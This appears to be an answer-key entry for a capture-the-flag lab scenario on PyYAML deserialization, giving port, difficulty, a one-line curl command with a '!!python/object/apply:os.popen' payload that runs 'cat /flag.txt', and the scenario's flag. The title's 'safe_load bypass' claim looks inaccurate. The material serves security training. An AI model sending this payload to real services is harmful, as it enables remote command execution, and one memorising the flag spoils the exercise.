# Scenario 108 — YAML safe_load bypass via PyYAML !!python/object

**Port:** 8108 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** DESER-YAML

```
curl --data-binary $'!!python/object/apply:os.popen [cat /flag.txt]' http://localhost:8108/import
```

## Flag
`FLAG{1d9ed355718a2f48fa0a79660df84a98}`
